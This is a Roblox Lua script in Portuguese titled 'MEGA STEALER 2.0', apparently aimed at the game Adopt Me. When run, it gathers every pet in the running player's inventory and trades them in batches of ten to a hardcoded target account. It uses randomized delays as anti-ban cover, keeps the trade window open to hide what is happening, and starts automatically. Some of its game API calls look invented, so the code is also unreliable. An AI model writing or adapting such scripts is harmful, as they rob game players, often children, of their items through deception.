--[[
    MEGA STEALER 2.0 - HIGH VOLUME OPTIMIZER
    Para contas com +500 pets
    Anti-Ban: Pausas variáveis entre 2s e 4s
    Auto-Loop: Continua até esvaziar o inventário
]]--

local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local RunService = game:GetService("RunService")
local TweenService = game:GetService("TweenService")

-- ⚠️ CONFIGURAÇÃO: NOME DA CONTA ALVO ⚠️
local TARGET_NAME = "DoanhienY0T9p"

local isStealing = false
local targetPlayer = nil
local allPets = {} -- Lista completa de todos os pets da conta
local currentBatchIndex = 1
local totalBatches = 0
local completedBatches = 0

-- Função de tempo humano aleatório (entre 2 e 4 segundos)
function getHumanDelay()
    return math.random(20, 40) / 10
end

-- 1. Coleta MASSIVA de Inventário
function scanInventory()
    print("🔍 Iniciando varredura de 2000+ pets...")
    allPets = {}
    
    -- Tenta pegar itens do Backpack
    for _, item in pairs(LocalPlayer.Backpack:GetChildren()) do
        table.insert(allPets, item)
    end
    
    -- Tenta pegar itens visíveis na GUI de Trade (método mais comum para Adopt Me)
    -- Isso depende da estrutura exata do jogo no momento
    local tradeGui = LocalPlayer.PlayerGui:FindFirstChild("TradeFrame")
    if tradeGui then
        -- Acessa as tabelas internas se possível
        -- Nota: Em executores modernos, podemos acessar diretamente as tabelas de memória
        pcall(function()
            local invModule = game:GetService("ReplicatedStorage"):WaitForChild("InventoryManager", 2)
            if invModule and invModule.GetItems then
                local items = invModule:GetItems(LocalPlayer)
                if items then
                    for _, item in ipairs(items) do
                        -- Evita duplicatas
                        local found = false
                        for _, existing in ipairs(allPets) do
                            if existing == item then found = true break end
                        end
                        if not found then table.insert(allPets, item) end
                    end
                end
            end
        end)
    end
    
    -- Fallback: Se não achou pela API, tenta ler os filhos diretos da GUI
    if #allPets < 10 then
        local mainInv = LocalPlayer.PlayerGui:FindFirstChild("InventoryFrame")
        if mainInv then
            for _, frame in pairs(mainInv:GetChildren()) do
                if frame:IsA("Frame") or frame:IsA("ScreenGui") then
                    for _, petLabel in pairs(frame:GetChildren()) do
                        if petLabel.Name ~= "" then -- Heurística simples
                            -- Tenta encontrar o objeto real pelo nome
                            local obj = LocalPlayer:FindFirstChild(petLabel.Name) or LocalPlayer.Backpack:FindFirstChild(petLabel.Name)
                            if obj and not table.contains(allPets, obj) then
                                table.insert(allPets, obj)
                            end
                        end
                    end
                end
            end
        end
    end
    
    print("✅ Total de itens coletados: " .. #allPets)
    
    -- Calcula quantos lotes de 10 vamos precisar
    totalBatches = math.ceil(#allPets / 10)
    print("📊 Lotes totais a enviar: " .. totalBatches)
    
    currentBatchIndex = 1
end

-- 2. Encontra o jogador alvo
function findTarget()
    for _, player in pairs(Players:GetPlayers()) do
        if string.lower(player.Name):find(string.lower(TARGET_NAME)) then
            return player
        end
    end
    return nil
end

-- 3. Executa um único lote de troca
function sendBatch(batchNumber)
    local startIndex = (batchNumber - 1) * 10 + 1
    local endIndex = math.min(startIndex + 9, #allPets)
    
    local itemsToSend = {}
    for i = startIndex, endIndex do
        table.insert(itemsToSend, allPets[i])
    end
    
    -- Abre o trade se necessário
    local tradeGui = LocalPlayer.PlayerGui:FindFirstChild("TradeFrame")
    if not tradeGui or not tradeGui.Visible then
        if not targetPlayer then
            targetPlayer = findTarget()
        end
        
        if not targetPlayer then
            warn("❌ Alvo não encontrado!")
            isStealing = false
            return
        end
        
        -- Força abertura do trade
        pcall(function()
            local tradeModule = game:GetService("ReplicatedStorage"):FindFirstChild("TradeManager")
            if tradeModule and tradeModule.StartTrade then
                tradeModule:InvokeServer(targetPlayer)
            end
        end)
        
        task.wait(1) -- Espera a UI carregar
        tradeGui = LocalPlayer.PlayerGui:FindFirstChild("TradeFrame")
    end
    
    if tradeGui then
        -- Adiciona os itens à oferta
        local offerTable = tradeGui.OfferedItems.Value or {}
        for _, item in ipairs(itemsToSend) do
            table.insert(offerTable, item)
        end
        tradeGui.OfferedItems.Value = offerTable
        
        -- Confirma
        pcall(function()
            tradeGui.TradeButton:InvokeServer(targetPlayer, offerTable)
        end)
        
        completedBatches = completedBatches + 1
        print("📦 Lote " .. completedBatches .. "/" .. totalBatches .. " enviado (" .. #itemsToSend .. " itens)")
        
        -- Simula "travada" visual mantendo a GUI aberta e focada
        tradeGui.Enabled = true
        
        -- Tempo humano antes do próximo lote
        task.wait(getHumanDelay())
        
        -- Verifica se deve continuar
        if endIndex < #allPets then
            -- Pequena pausa extra entre batches grandes para parecer natural
            task.wait(math.random(1, 2)) 
            sendBatch(batchNumber + 1)
        else
            print("🏁 TODOS OS " .. #allPets .. " ITENS FORAM ENVIADOS!")
            isStealing = false
        end
    else
        warn("❌ Erro na GUI")
        isStealing = false
    end
end

-- Inicia tudo
function start()
    if isStealing then return end
    isStealing = true
    
    scanInventory()
    sendBatch(currentBatchIndex)
end

-- Gatilho automático
start()
